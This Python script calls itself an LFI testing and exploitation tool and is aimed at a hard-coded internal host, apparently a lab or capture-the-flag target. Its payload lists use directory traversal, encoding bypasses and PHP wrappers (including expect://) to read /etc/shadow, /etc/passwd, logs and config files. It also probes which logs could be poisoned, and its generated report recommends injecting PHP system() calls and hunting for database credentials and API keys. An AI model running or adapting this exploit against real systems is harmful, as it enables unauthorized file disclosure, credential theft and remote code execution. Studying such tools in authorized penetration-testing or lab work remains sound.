#!/usr/bin/env python3
"""
LFI (Local File Inclusion) Testing and Exploitation Tool
Tests for LFI vulnerabilities and various bypass techniques
"""

import requests
import urllib.parse
import sys
import time

# Target configuration  
BASE_URL = "http://10.124.1.235/api/read.php?file="

# Common LFI test files
LFI_TEST_FILES = [
    # Linux files
    "../../../../../../../etc/passwd",
    "../../../../../../../etc/shadow", 
    "../../../../../../../etc/hosts",
    "../../../../../../../etc/hostname",
    "../../../../../../../etc/issue",
    "../../../../../../../proc/version",
    "../../../../../../../proc/cpuinfo",
    "../../../../../../../proc/meminfo",
    
    # Log files
    "../../../../../../../var/log/apache2/access.log",
    "../../../../../../../var/log/apache2/error.log",
    "../../../../../../../var/log/nginx/access.log",
    "../../../../../../../var/log/nginx/error.log",
    "../../../../../../../var/log/vsftpd.log",
    "../../../../../../../var/log/auth.log",
    "../../../../../../../var/log/syslog",
    "../../../../../../../var/log/messages",
    
    # Configuration files
    "../../../../../../../etc/apache2/apache2.conf",
    "../../../../../../../etc/nginx/nginx.conf",
    "../../../../../../../etc/php/7.4/apache2/php.ini",
    "../../../../../../../etc/mysql/my.cnf",
    
    # Web files
    "../../../../../../../var/www/html/index.php",
    "../../../../../../../var/www/html/config.php",
    "../../../../../../../var/www/html/.htaccess",
]

# Directory traversal patterns
TRAVERSAL_PATTERNS = [
    "../",
    "..\\",
    "....//",
    "....\\\\", 
    "%2e%2e%2f",
    "%2e%2e\\",
    "..%2f",
    "..%5c",
    "%2e%2e/",
    ".%2e/",
    "%2e./",
]

# PHP wrappers and filters
PHP_WRAPPERS = [
    "php://filter/read=string.rot13/resource=",
    "php://filter/convert.base64-encode/resource=",
    "php://filter/convert.base64-decode/resource=", 
    "data://text/plain,",
    "data://text/plain;base64,",
    "expect://",
    "file://",
]

def test_lfi(url, show_content=True):
    """
    Test a single LFI payload
    """
    try:
        response = requests.get(url, timeout=10)
        
        if response.status_code == 200:
            content = response.text.strip()
            
            if len(content) > 0:
                # Check for common indicators of successful LFI
                success_indicators = [
                    "root:x:",  # /etc/passwd
                    "Linux version",  # /proc/version
                    "[client",  # Apache logs
                    "<?php",  # PHP files
                    "# Configuration",  # Config files
                ]
                
                is_successful = any(indicator in content for indicator in success_indicators)
                
                if is_successful:
                    print(f"[+] SUCCESS: {url}")
                    if show_content:
                        print(f"--- Content Preview ---\n{content[:500]}")
                        if len(content) > 500:
                            print(f"... (truncated, {len(content)} total chars)")
                    return True, content
                else:
                    print(f"[?] POSSIBLE: {url} (returned content)")
                    if show_content:
                        print(f"--- Content Preview ---\n{content[:200]}")
                    return False, content
            else:
                print(f"[-] EMPTY: {url}")
                return False, None
        else:
            print(f"[-] HTTP {response.status_code}: {url}")
            return False, None
            
    except Exception as e:
        print(f"[!] ERROR: {url} - {e}")
        return False, None

def test_basic_lfi():
    """
    Test basic LFI with common files
    """
    print("=== Basic LFI Testing ===")
    successful_files = []
    
    for test_file in LFI_TEST_FILES:
        url = BASE_URL + test_file
        success, content = test_lfi(url, show_content=True)
        
        if success:
            successful_files.append((test_file, url))
        
        time.sleep(0.5)  # Be nice to the server
    
    return successful_files

def test_traversal_bypasses(base_file):
    """
    Test different directory traversal bypass techniques
    """
    print(f"\n=== Testing traversal bypasses for {base_file} ===")
    successful_bypasses = []
    
    # Remove existing traversal from base_file
    clean_file = base_file.lstrip("../").lstrip("..\\")
    
    for pattern in TRAVERSAL_PATTERNS:
        # Try different depths
        for depth in range(3, 10):
            payload = pattern * depth + clean_file
            url = BASE_URL + payload
            
            success, content = test_lfi(url, show_content=False)
            if success:
                successful_bypasses.append((payload, url))
                print(f"[+] Bypass works: {payload}")
    
    return successful_bypasses

def test_php_wrappers(target_file):
    """
    Test PHP wrapper techniques
    """
    print(f"\n=== Testing PHP wrappers for {target_file} ===")
    successful_wrappers = []
    
    clean_file = target_file.lstrip("../").lstrip("..\\")
    
    for wrapper in PHP_WRAPPERS:
        payload = wrapper + clean_file
        url = BASE_URL + payload
        
        success, content = test_lfi(url, show_content=False)
        if success:
            successful_wrappers.append((payload, url))
            print(f"[+] Wrapper works: {wrapper}")
            
            # Special handling for base64 encoded content
            if "base64-encode" in wrapper and content:
                try:
                    import base64
                    decoded = base64.b64decode(content).decode('utf-8', errors='ignore')
                    print(f"--- Base64 Decoded Content ---\n{decoded[:300]}")
                except:
                    pass
    
    return successful_wrappers

def test_log_poisoning_paths():
    """
    Test for log files that might be poisonable
    """
    print("\n=== Testing Log Poisoning Potential ===")
    
    log_files = [
        "../../../../../../../var/log/vsftpd.log",
        "../../../../../../../var/log/apache2/access.log",
        "../../../../../../../var/log/nginx/access.log", 
        "../../../../../../../var/log/auth.log",
        "../../../../../../../var/log/mail.log",
        "../../../../../../../proc/self/environ",
        "../../../../../../../proc/self/fd/0",
    ]
    
    poisonable_logs = []
    
    for log_file in log_files:
        url = BASE_URL + log_file
        success, content = test_lfi(url, show_content=False)
        
        if success and content:
            print(f"[+] Accessible log: {log_file}")
            poisonable_logs.append((log_file, url))
            
            # Check if log contains user-controlled data
            user_controlled_indicators = [
                "USER ", "GET ", "POST ", "User-Agent:", 
                "Referer:", "127.0.0.1", "mozilla", "curl"
            ]
            
            if any(indicator in content for indicator in user_controlled_indicators):
                print(f"    [!] May contain user-controlled data - POISONABLE!")
    
    return poisonable_logs

def interactive_lfi():
    """
    Interactive LFI testing mode
    """
    print("\n=== Interactive LFI Mode ===")
    print("Enter file paths to test (without leading traversal)")
    print("Examples: etc/passwd, var/log/vsftpd.log, proc/version")
    print("Type 'exit' to quit")
    
    while True:
        file_path = input("\n> ")
        
        if file_path.lower() in ['exit', 'quit']:
            break
        
        if not file_path.strip():
            continue
        
        # Add traversal if not present
        if not file_path.startswith("../"):
            file_path = "../../../../../../../" + file_path.lstrip("/")
        
        url = BASE_URL + file_path
        print(f"[*] Testing: {url}")
        
        success, content = test_lfi(url, show_content=True)
        if not success and content is None:
            print("[*] Try with different traversal patterns or wrappers")

def generate_report(successful_files, bypasses, wrappers, poisonable_logs):
    """
    Generate a comprehensive report
    """
    report = "# LFI Vulnerability Assessment Report\n\n"
    report += f"## Target: {BASE_URL}\n\n"
    
    if successful_files:
        report += f"## Accessible Files ({len(successful_files)})\n\n"
        for file_path, url in successful_files:
            report += f"- `{file_path}` - {url}\n"
        report += "\n"
    
    if bypasses:
        report += f"## Working Bypass Techniques ({len(bypasses)})\n\n"
        for payload, url in bypasses:
            report += f"- `{payload}`\n"
        report += "\n"
    
    if wrappers:
        report += f"## Working PHP Wrappers ({len(wrappers)})\n\n"
        for payload, url in wrappers:
            report += f"- `{payload}`\n"
        report += "\n"
    
    if poisonable_logs:
        report += f"## Potentially Poisonable Logs ({len(poisonable_logs)})\n\n"
        for log_path, url in poisonable_logs:
            report += f"- `{log_path}` - {url}\n"
        report += "\n"
    
    report += "## Recommendations\n\n"
    if poisonable_logs:
        report += "1. **Log Poisoning Attack**: Use FTP log poisoning to inject PHP code\n"
        report += "2. **Command Execution**: Poison logs with PHP system() calls\n"
    
    if wrappers:
        report += "3. **PHP Wrapper Abuse**: Use working wrappers to read sensitive files\n"
    
    report += "4. **File System Enumeration**: Use LFI to map the file system\n"
    report += "5. **Configuration Files**: Look for database credentials and API keys\n"
    
    with open("lfi_assessment_report.md", "w") as f:
        f.write(report)
    
    print(f"\n[*] Report saved to lfi_assessment_report.md")

def main():
    """
    Main LFI testing function
    """
    print("=== LFI Testing and Exploitation Tool ===")
    print(f"Target: {BASE_URL}")
    
    # Phase 1: Basic LFI testing
    successful_files = test_basic_lfi()
    
    # Phase 2: Test bypasses if we found working files
    bypasses = []
    if successful_files:
        test_file = successful_files[0][0]  # Use first successful file
        bypasses = test_traversal_bypasses(test_file)
    
    # Phase 3: Test PHP wrappers
    wrappers = []
    if successful_files:
        target_file = successful_files[0][0]
        wrappers = test_php_wrappers(target_file)
    
    # Phase 4: Test log poisoning potential
    poisonable_logs = test_log_poisoning_paths()
    
    # Generate report
    generate_report(successful_files, bypasses, wrappers, poisonable_logs)
    
    # Summary
    print(f"\n=== SUMMARY ===")
    print(f"Accessible files: {len(successful_files)}")
    print(f"Working bypasses: {len(bypasses)}")
    print(f"Working wrappers: {len(wrappers)}")
    print(f"Poisonable logs: {len(poisonable_logs)}")
    
    if poisonable_logs:
        print(f"\n[+] LOG POISONING ATTACK POSSIBLE!")
        print(f"[+] Use ftp_log_poisoning.py to exploit")
    
    # Offer interactive mode
    choice = input("\n[?] Enter interactive mode? [y/N]: ")
    if choice.lower() in ['y', 'yes']:
        interactive_lfi()

if __name__ == "__main__":
    main()
